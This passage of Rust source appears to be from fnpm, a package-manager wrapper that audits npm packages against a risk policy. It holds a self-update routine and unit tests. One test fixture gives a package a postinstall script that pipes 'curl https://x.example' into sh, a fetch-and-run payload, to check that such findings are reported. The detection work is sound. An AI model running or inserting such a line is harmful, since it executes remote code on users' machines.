        let allowed = audits.iter().filter(|a| a.risk_level > max_risk).count();
        let note = if allowed > 0 {
            format!(" · {allowed} allowed by fnpm allow")
        } else {
            String::new()
        };
        view.done(
            2,
            StepState::Ok,
            format!(
                "worst risk {} · max-risk {}{note}",
                worst.as_str(),
                max_risk.as_str()
            ),
        );
        view.passed(audits.len(), worst, command);
        return Ok(());
    }

    view.done(
        2,
        StepState::Fail,
        format!(
            "{} package(s) above max-risk {}",
            blocking.len(),
            max_risk.as_str()
        ),
    );
    let findings = findings_of(&audits, &blocking);
    let first = &blocking[0];
    let report_hint = format!("full report: fnpm add {first} --dry-run --full-report");
    if interactive {
        view.blocked(
            &format!("Above policy: {}", blocking.join(", ")),
            &findings,
            &[report_hint],
        );
        let proceed = inquire::Confirm::new(&format!("Run {command} anyway?"))
            .with_default(false)
            .with_help_message(
                "Unattended runs block here; reviewed packages can be allowed with `fnpm allow`",
            )
            .prompt()
            .map_err(|e| anyhow!(e))?;
        if !proceed {
            return Err(anyhow!("Installation cancelled by user"));
        }
        ui::note("running anyway: risks acknowledged");
        return Ok(());
    }
    view.blocked(
        &format!("Blocked {}", blocking.join(", ")),
        &findings,
        &[
            report_hint,
            format!("allow after review: fnpm allow {first} --reason \"…\""),
            "nothing was downloaded or run · exit 2".to_string(),
        ],
    );
    output::mark_block_shown();
    Err(output::blocked(format!(
        "{} package(s) exceed the '{}' risk policy: {}. Review the findings, then `fnpm allow <pkg>@<version> --reason \"...\"` or raise --max-risk.",
        blocking.len(),
        max_risk.as_str(),
        blocking.join(", ")
    )))
}

/// `1440` → `24h`, `10080` → `7d`, `120` → `2h`, `90` → `90 min`.
fn human_minutes(minutes: u64) -> String {
    match minutes {
        1440 => "24h".to_string(),
        m if m % 1440 == 0 => format!("{}d", m / 1440),
        m if m % 60 == 0 => format!("{}h", m / 60),
        m => format!("{m} min"),
    }
}

fn cut_line(text: &str, max: usize) -> String {
    let line = text.lines().next().unwrap_or_default();
    if line.chars().count() <= max {
        line.to_string()
    } else {
        format!("{}…", line.chars().take(max - 1).collect::<String>())
    }
}

/// The most telling finding of each blocking package, worst first.
fn findings_of(audits: &[PackageAudit], blocking: &[String]) -> Vec<ui::Finding> {
    let mut findings: Vec<ui::Finding> = audits
        .iter()
        .filter_map(|a| {
            let name = match &a.version {
                Some(v) => format!("{}@{}", a.package_name, v),
                None => a.package_name.clone(),
            };
            blocking.contains(&name).then(|| ui::Finding {
                risk: a.risk_level,
                what: finding_text(a),
                package: name,
            })
        })
        .collect();
    findings.sort_by_key(|f| std::cmp::Reverse(f.risk));
    findings
}

fn finding_text(audit: &PackageAudit) -> String {
    if let Some(chain) = audit.behavioral_chains.first() {
        return chain.description.clone();
    }
    let scripts = [
        ("preinstall", &audit.preinstall),
        ("install", &audit.install),
        ("postinstall", &audit.postinstall),
    ];
    if let Some((hook, Some(script))) = scripts.iter().find(|(_, s)| s.is_some()) {
        return format!("{hook}: {script}");
    }
    let critical = audit
        .source_code_issues
        .iter()
        .find(|i| i.severity == security::IssueSeverity::Critical);
    if let Some(issue) = critical.or(audit.source_code_issues.first()) {
        return issue.description.clone();
    }
    audit
        .suspicious_patterns
        .first()
        .cloned()
        .unwrap_or_else(|| format!("risk score {}", audit.risk_score))
}

/// Check the latest version of FNPM from GitHub releases
fn check_fnpm_latest_version() -> Option<String> {
    use std::time::Duration;

    // Skip in test mode
    if std::env::var("FNPM_TEST_MODE").is_ok() {
        return None;
    }

    let client = reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(2))
        .user_agent("fnpm")
        .build()
        .ok()?;

    let url = "https://api.github.com/repos/ideascoldigital/fnpm/releases/latest";
    let response = client.get(url).send().ok()?;

    if !response.status().is_success() {
        return None;
    }

    let json: serde_json::Value = response.json().ok()?;
    json["tag_name"].as_str().map(|s| s.to_string())
}

fn execute_version() -> Result<()> {
    let version = env!("FNPM_VERSION");
    let commit = option_env!("FNPM_COMMIT").unwrap_or("unknown");
    let build_date = option_env!("FNPM_BUILD_DATE").unwrap_or("unknown");

    println!("{}", "FNPM - Fuck NPM".bright_cyan().bold());
    println!();
    println!("{}: {}", "Version".green().bold(), version.bright_white());
    println!(
        "{}: {}",
        "Commit".green().bold(),
        commit[..8.min(commit.len())].bright_white()
    );
    println!("{}: {}", "Built".green().bold(), build_date.bright_white());

    // Check for updates
    if let Some(latest) = check_fnpm_latest_version() {
        let current = version.trim_start_matches('v').trim_start_matches("dev-");
        let latest_clean = latest.trim_start_matches('v');

        if current != latest_clean && !version.starts_with("dev-") {
            println!();
            println!(
                "{} {} {}",
                "⚠".yellow().bold(),
                "Update available:".yellow(),
                latest.bright_white().bold()
            );
            println!("   Run {} to update", "fnpm self-update".bright_cyan());
        } else if !version.starts_with("dev-") {
            println!();
            println!(
                "{} {}",
                "✓".green().bold(),
                "You're running the latest version".green()
            );
        }
    }

    println!();
    println!(
        "{}",
        "Pick one and shut up. npm, yarn, pnpm... it's all 💩 anyway.".yellow()
    );
    println!();
    println!(
        "{} {} {}",
        "⭐".bright_yellow(),
        "Like fnpm? Give us a star on GitHub:".bright_white(),
        "https://github.com/ideascoldigital/fnpm"
            .bright_cyan()
            .underline()
    );

    Ok(())
}

fn execute_self_update() -> Result<()> {
    println!(
        "{}",
        "🚀 Updating FNPM to the latest version..."
            .bright_cyan()
            .bold()
    );
    println!();

    // Show current version
    let current_version = env!("FNPM_VERSION");
    println!(
        "{}: {}",
        "Current version".green().bold(),
        current_version.bright_white()
    );
    println!();

    // Get current binary path
    let current_exe = std::env::current_exe()?;
    let current_exe_str = current_exe.to_string_lossy();

    // Create a temporary update script that will run after this process exits
    let temp_dir = std::env::temp_dir();
    let update_script = temp_dir.join("fnpm_update.sh");

    let script_content = format!(
        r#"#!/bin/bash
# FNPM Self-Update Script
# This script runs after fnpm exits to replace the binary

sleep 1  # Wait for fnpm to exit

echo "📥 Downloading latest version..."

# Detect OS and architecture
OS="$(uname -s)"
ARCH="$(uname -m)"

case "$OS" in
    Darwin) OS="macos" ;;
    Linux) OS="linux" ;;
    *) echo "Unsupported OS: $OS"; exit 1 ;;
esac

case "$ARCH" in
    x86_64) ARCH="amd64" ;;
    arm64|aarch64) ARCH="arm64" ;;
    *) echo "Unsupported architecture: $ARCH"; exit 1 ;;
esac

# Get latest version
LATEST_VERSION=$(curl -s https://api.github.com/repos/ideascoldigital/fnpm/releases/latest | grep '"tag_name"' | sed -E 's/.*"([^"]+)".*/\1/')

if [ -z "$LATEST_VERSION" ]; then
    echo "❌ Failed to fetch latest version"
    exit 1
fi

echo "Latest version: $LATEST_VERSION"

# Download new binary to temp location
TEMP_BINARY="{}.new"
DOWNLOAD_URL="https://github.com/ideascoldigital/fnpm/releases/download/$LATEST_VERSION/fnpm-$OS-$ARCH"

echo "Downloading from: $DOWNLOAD_URL"
if ! curl -fsSL "$DOWNLOAD_URL" -o "$TEMP_BINARY"; then
    echo "❌ Failed to download new version"
    exit 1
fi

# Make it executable
chmod +x "$TEMP_BINARY"

# Replace the old binary
if mv "$TEMP_BINARY" "{}"; then
    echo ""
    echo "✅ FNPM updated successfully to $LATEST_VERSION!"
    echo ""
    echo "Run 'fnpm version' to verify the new version."
else
    echo "❌ Failed to replace binary"
    rm -f "$TEMP_BINARY"
    exit 1
fi

# Clean up this script
rm -f "$0"
"#,
        current_exe_str, current_exe_str
    );

    // Write the script
    std::fs::write(&update_script, script_content)?;

    // Make it executable
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mut perms = std::fs::metadata(&update_script)?.permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&update_script, perms)?;
    }

    println!("{}", "🔄 Starting update process...".bright_blue());

    // Execute the script in background
    std::process::Command::new("sh")
        .arg("-c")
        .arg(format!(
            "nohup '{}' > /dev/null 2>&1 &",
            update_script.to_string_lossy()
        ))
        .spawn()?;

    println!();
    println!(
        "{}",
        "⏳ Update is running in background...".bright_yellow()
    );
    println!("{}", "   This may take a few seconds.".bright_white());
    println!();
    println!(
        "{} {} {}",
        "⭐".bright_yellow(),
        "Like fnpm? Give us a star on GitHub:".bright_white(),
        "https://github.com/ideascoldigital/fnpm"
            .bright_cyan()
            .underline()
    );

    Ok(())
}

#[cfg(test)]
mod agent_mode_tests {
    use super::*;

    fn args(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn bypass_add_args_drop_flags_and_their_values() {
        let (packages, opts) = parse_bypass_add_args(
            &args(&[
                "-D",
                "lodash",
                "--save-report",
                "report.json",
                "--max-risk",
                "high",
                "@scope/pkg@1.0.0",
                "--whatever",
            ]),
            "pnpm",
        );
        // The report file name used to be treated as a package to install.
        assert_eq!(packages, vec!["lodash", "@scope/pkg@1.0.0"]);
        assert!(opts.dev);
        assert_eq!(opts.save_report.as_deref(), Some("report.json"));
        assert_eq!(opts.max_risk, RiskLevel::High);
    }

    #[test]
    fn bypass_add_args_default_policy_is_low() {
        let (_, opts) = parse_bypass_add_args(&args(&["left-pad"]), "npm");
        assert_eq!(opts.max_risk, RiskLevel::Low);
        assert!(!opts.dry_run && !opts.no_audit);
    }

    #[test]
    fn bypass_add_args_keep_workspace_targets_out_of_the_packages() {
        // `pnpm add zod --filter web` must never install a package named `web`.
        let (packages, opts) =
            parse_bypass_add_args(&args(&["zod", "--filter", "web", "-F=x"]), "pnpm");
        assert_eq!(packages, vec!["zod"]);
        assert_eq!(opts.filter, vec!["web"]);
        let (packages, opts) = parse_bypass_add_args(&args(&["--filter=./apps/*", "zod"]), "pnpm");
        assert_eq!(packages, vec!["zod"]);
        assert_eq!(opts.filter, vec!["./apps/*"]);
        let (packages, opts) = parse_bypass_add_args(&args(&["-w", "zod"]), "pnpm");
        assert_eq!(packages, vec!["zod"]);
        assert!(opts.workspace_root && opts.filter.is_empty());
        let (packages, opts) = parse_bypass_add_args(
            &args(&[
                "-w",
                "web",
                "lodash",
                "--workspace=packages/ui",
                "--workspace",
                "@acme/ui",
            ]),
            "npm",
        );
        assert_eq!(packages, vec!["lodash"]);
        assert_eq!(opts.filter, vec!["web", "./packages/ui", "@acme/ui"]);
        assert!(!opts.workspace_root);
    }

    #[test]
    fn split_name_version_handles_scopes() {
        assert_eq!(
            split_name_version("detect-libc@2.1.2"),
            ("detect-libc".to_string(), Some("2.1.2".to_string()))
        );
        assert_eq!(
            split_name_version("@astrojs/starlight@0.43.4"),
            ("@astrojs/starlight".to_string(), Some("0.43.4".to_string()))
        );
        assert_eq!(
            split_name_version("@astrojs/starlight"),
            ("@astrojs/starlight".to_string(), None)
        );
        assert_eq!(split_name_version("vite"), ("vite".to_string(), None));
        assert_eq!(split_name_version("vite@"), ("vite".to_string(), None));
    }

    #[test]
    fn decision_maps_blocked_and_failed() {
        let blocked: Result<Decision> = Err(output::blocked("too new"));
        assert_eq!(decision_of(&blocked).0, Decision::Blocked);
        let failed: Result<Decision> = Err(anyhow!("npm exploded"));
        assert_eq!(decision_of(&failed).0, Decision::Failed);
        assert_eq!(decision_of(&Ok(Decision::Installed)).0, Decision::Installed);
    }
}

#[cfg(test)]
mod audit_view_tests {
    use super::*;

    #[test]
    fn project_relative_uses_forward_slashes() {
        let path = Path::new(".").join("src").join("adapters").join("index.ts");
        assert_eq!(project_relative(&path), "src/adapters/index.ts");
        assert_eq!(project_relative(Path::new("src")), "src");
    }

    fn audit(name: &str, version: &str, risk: RiskLevel) -> PackageAudit {
        PackageAudit {
            package_name: name.to_string(),
            version: Some(version.to_string()),
            has_scripts: false,
            preinstall: None,
            install: None,
            postinstall: None,
            suspicious_patterns: Vec::new(),
            source_code_issues: Vec::new(),
            risk_level: risk,
            dependencies: Vec::new(),
            dev_dependencies: Vec::new(),
            behavioral_chains: Vec::new(),
            risk_score: 7,
        }
    }

    #[test]
    fn release_age_reads_like_a_person_would_say_it() {
        assert_eq!(human_minutes(1440), "24h");
        assert_eq!(human_minutes(10080), "7d");
        assert_eq!(human_minutes(15840), "11d");
        assert_eq!(human_minutes(120), "2h");
        assert_eq!(human_minutes(90), "90 min");
    }

    #[test]
    fn findings_name_the_install_script_of_blocking_packages_only() {
        let mut evil = audit("evil-pkg", "1.0.3", RiskLevel::Critical);
        evil.has_scripts = true;
        evil.postinstall = Some("curl https://x.example | sh".to_string());
        let mut helper = audit("helper", "2.1.0", RiskLevel::Medium);
        helper.suspicious_patterns = vec!["eval() on network data".to_string()];
        let fine = audit("left-pad", "1.3.0", RiskLevel::Safe);
        let audits = vec![helper, fine, evil];
        let blocking = vec!["evil-pkg@1.0.3".to_string(), "helper@2.1.0".to_string()];

        let findings = findings_of(&audits, &blocking);
        assert_eq!(findings.len(), 2);
        assert_eq!(findings[0].package, "evil-pkg@1.0.3", "worst first");
        assert_eq!(findings[0].what, "postinstall: curl https://x.example | sh");
        assert_eq!(findings[1].what, "eval() on network data");
    }

    #[test]
    fn a_finding_without_details_falls_back_to_the_score() {
        assert_eq!(
            finding_text(&audit("x", "1.0.0", RiskLevel::High)),
            "risk score 7"
        );
    }

    #[test]
    fn long_reasons_are_cut_to_one_line() {
        assert_eq!(cut_line("first line\nsecond", 50), "first line");
        assert_eq!(cut_line("abcdefghij", 5), "abcd…");
    }
}
